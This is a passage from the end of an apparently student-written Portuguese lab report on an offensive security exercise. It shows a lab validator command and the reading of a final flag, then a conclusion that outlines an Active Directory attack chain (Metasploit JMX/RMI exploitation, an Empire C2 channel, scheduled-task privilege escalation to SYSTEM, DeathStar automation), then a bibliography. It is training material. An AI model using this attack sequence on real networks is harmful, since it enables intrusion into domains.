-File C:\TP5-Lab\Validator\unlock-tp5-flag.ps1 ^
-Stage ProjectBlock
```
Em seguida foi realizada a leitura da flag final:

```bash
shell type C:\TP5-Flags\flag_project_block_complete.txt
```
A execução retornou:

center
\Huge
FLAG\TP5\_V2\_PROJECT\_BLOCK\_CONSOLIDADO\
center

## Conclusão

Os resultados obtidos durante a execução do Projeto de Bloco demonstraram, de forma prática, todas as principais etapas de uma operação ofensiva em um ambiente Active Directory. A cadeia de ataque evidenciou como vulnerabilidades aparentemente independentes podem ser exploradas de maneira sequencial até culminar no comprometimento completo do controlador de domínio.

A utilização do Armitage e do Metasploit Framework possibilitou a obtenção do acesso inicial ao servidor por meio da exploração do serviço Java JMX/RMI. Posteriormente, a implantação do Empire permitiu estabelecer um canal de comando e controle capaz de executar atividades avançadas de pós-exploração, reconhecimento interno e enumeração do domínio.

Na etapa seguinte foi explorada uma configuração insegura em uma tarefa agendada do Windows, permitindo elevar os privilégios do agente para o contexto NT AUTHORITY\SYSTEM. Essa atividade demonstrou que falhas de configuração podem representar riscos tão significativos quanto vulnerabilidades de software, principalmente quando envolvem permissões excessivas sobre arquivos executados por contas privilegiadas.

Também foi avaliada a utilização da ferramenta DeathStar como mecanismo de automação para operações ofensivas em Active Directory. Embora a automação completa não tenha sido possível devido à incompatibilidade entre a versão 0.2.0 da ferramenta e a API REST v2 do Empire 6.5.0, a análise permitiu compreender sua arquitetura de funcionamento e documentar tecnicamente essa limitação, conforme previsto pelo laboratório.

A obtenção de todas as flags disponibilizadas durante o projeto confirmou o sucesso da operação ofensiva e validou a correta execução de todas as etapas propostas. Além disso, o laboratório evidenciou a importância da adoção de práticas de hardening, do princípio do menor privilégio, da revisão periódica de permissões, da atualização de sistemas legados e da implementação de mecanismos contínuos de monitoramento e detecção.

Por fim, conclui-se que exercícios práticos dessa natureza constituem uma importante ferramenta para o desenvolvimento de competências técnicas em Segurança Ofensiva, permitindo compreender, de forma aplicada, o ciclo completo de comprometimento de ambientes Windows e Active Directory, bem como os mecanismos necessários para sua adequada proteção.

thebibliography99

bishop
BISHOP, Matt.
*Computer Security: Art and Science*.
2. ed.
Boston: Addison-Wesley, 2019.

stallings
STALLINGS, William; BROWN, Lawrie.
*Computer Security: Principles and Practice*.
4. ed.
Pearson, 2018.

nist
NATIONAL INSTITUTE OF STANDARDS AND TECHNOLOGY.
*Security and Privacy Controls for Information Systems and Organizations*.
NIST Special Publication 800-53 Revision 5, 2020.

mitre
MITRE CORPORATION.
*MITRE ATT\&CK Framework*.
Disponível em: <https://attack.mitre.org>. Acesso em: jul. 2026.

iso27001
INTERNATIONAL ORGANIZATION FOR STANDARDIZATION.
*ISO/IEC 27001:2022 -- Information Security, Cybersecurity and Privacy Protection -- Information Security Management Systems*.
Genebra: ISO, 2022.

redteam
VEST, Joe; TUBBERVILLE, James.
*Red Team Development and Operations: A Practical Guide*.
Syngress, 2018.

metasploit
KENNEDY, David; O'GORMAN, Jim; KEARNS, Devon; AHARONI, Mati.
*Metasploit: The Penetration Tester's Guide*.
No Starch Press, 2011.

thebibliography
